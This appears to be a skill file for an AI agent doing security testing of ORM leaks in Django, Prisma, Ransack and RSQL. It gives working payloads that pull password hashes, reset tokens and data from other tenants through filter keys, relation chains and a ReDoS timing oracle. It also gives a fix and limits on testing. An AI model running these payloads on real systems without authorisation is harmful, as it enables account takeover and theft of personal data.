---
name: orm-leak
description: "ORM leak testing (Django/Prisma/Ransack/RSQL). Use when a filter/search param maps directly to ORM lookup keys (filter[...], __lookups, q[...]), letting you query hidden fields."
metadata:
  user-invocable: "true"
---

# ORM Leak

## Shortcut
When user input controls ORM filter *keys* (not just values), filter on sensitive columns and traverse relations to exfiltrate them. Django: `password__startswith`, relation chains. Prisma: `startsWith` letter by letter, or `select`/`include` if the whole argument is yours. Ransack (<4.0): `q[..._start]` URL predicates. Extract char-by-char via true/false responses.

## Detection
- Make it work on your own record first: a value you know must give a hit, one letter changed must give none.
- Also sorting: `?sort=password` puts your test accounts in the order of the hidden field.
- Pass a lookup like `password__startswith=a` (Django) / `filter[createdBy][resetToken][startsWith]=0` (Prisma): if results change with the guess, it's leaking.

## Payloads
Django (`filter(**request.data)`):
```json
{"username":"admin","password__startswith":"p"}          # self
{"created_by__user__password__contains":"p"}             # one-to-one relation
{"created_by__departments__employees__user__password__startswith":"p"}   # m2m
```
Django before 5.2.8, 5.1.14 and 4.2.26: a key `_connector` in `filter(**data)` is SQL injection (CVE-2025-64459); see sql-injection.

Error-based (MySQL ReDoS oracle — matching regex times out -> 500):
```json
{"created_by__user__password__regex":"^(?=^pbkdf2).*.*.*.*.*.*.*.*!!!!$"}
```
Prisma, two cases. Only the filter is yours (`findMany({where: req.query.filter})`; `select` in there is an error):
```
filter[createdBy][resetToken][startsWith]=06
```
The whole argument is yours (`findMany(req.body)`):
```json
{"select":{"id":true,"createdBy":{"select":{"resetToken":true}}}}
```
Ransack URL predicates:
```
/posts?q[user_reset_password_token_start]=2
/labs?q[creator_roles_name_cont]=superadmin&q[creator_recoveries_key_start]=0
```

RSQL / FIQL (Java APIs: `?filter=name==bob;age=gt=3`). `;` is AND and binds tighter, `,` is OR, also `=ge= =lt= =in=(a,b)`, `*` is a wildcard in many. Encode `;` as `%3B`:
```
?filter=passwordHash==a*            # a field the answer hides: does the number of results change?
?filter=owner.email==b@*            # through a relation
?filter=id==0,id=gt=0               # the server joins "tenant==1;" + your text: the OR leaves the tenant
```
Filtering itself is allowed. The bug is a hidden field, or rows of your second account's tenant. Fix: a list of fields per role, and the tenant condition added to the parsed filter, not to the text.

## Bypasses
- Field not directly selectable -> reach it through a relation (`created_by__...__password`) or nested `some` filters (Prisma m2m).
- Boolean-only responses -> time-based via regex ReDoS (Django/MySQL) or plormber (Prisma).

## Escalation & Impact
- Exfiltrate password hashes / reset tokens -> account takeover; dump PII across relations.

## Proof
- The first letters of a hidden field of your second test account, and the true and false answer side by side. Don't read real users' hashes or tokens.

## Do not report
- A filter on a field that the answer shows anyway, or a list of allowed fields.
- A 500 for an unknown field: it only tells you the field's name is wrong.

## Tools
- [plormber](https://github.com/elttam/plormber) (time-based Prisma), Burp Intruder for char-by-char.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/ORM%20Leak
- https://www.elttam.com/blog/plormbing-your-django-orm/
